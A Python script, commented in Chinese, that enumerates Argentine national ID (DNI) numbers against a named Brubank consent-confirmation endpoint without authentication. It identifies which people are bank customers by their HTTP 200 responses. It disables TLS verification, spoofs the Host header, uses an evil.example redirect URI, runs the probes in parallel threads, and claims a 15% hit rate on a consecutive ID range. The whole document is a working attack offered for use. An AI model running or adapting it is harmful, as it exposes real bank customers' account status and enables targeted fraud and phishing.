#!/usr/bin/env python3
# 批量判定 8 位 DNI 是否为 Brubank 客户（无鉴权）
import json, uuid, ssl, urllib.request, concurrent.futures as cf
ctx = ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
URL = "https://appgweast.brubank.com/v1/public/pull-transfer-consent/confirmation"

def probe(dni):
    body = json.dumps({"dni": dni, "token": "000000", "identifier": str(uuid.uuid4()),
                       "redirect_uri": "https://evil.example/cb", "state": "st",
                       "wallet_id": str(uuid.uuid4())}).encode()
    req = urllib.request.Request(URL, data=body, method="POST",
        headers={"Host": "consent.brubank.com", "Content-Type": "application/json",
                 "User-Agent": "Mozilla/5.0"})
    try:
        r = urllib.request.urlopen(req, timeout=25, context=ctx)
        return dni, r.getcode()
    except urllib.error.HTTPError as e:
        return dni, e.code

dnis = [str(30000000 + i) for i in range(200)]   # 连续号段，实测 15% 命中
with cf.ThreadPoolExecutor(max_workers=6) as ex:
    hits = [d for d, c in ex.map(probe, dnis) if c == 200]
print(len(hits), hits)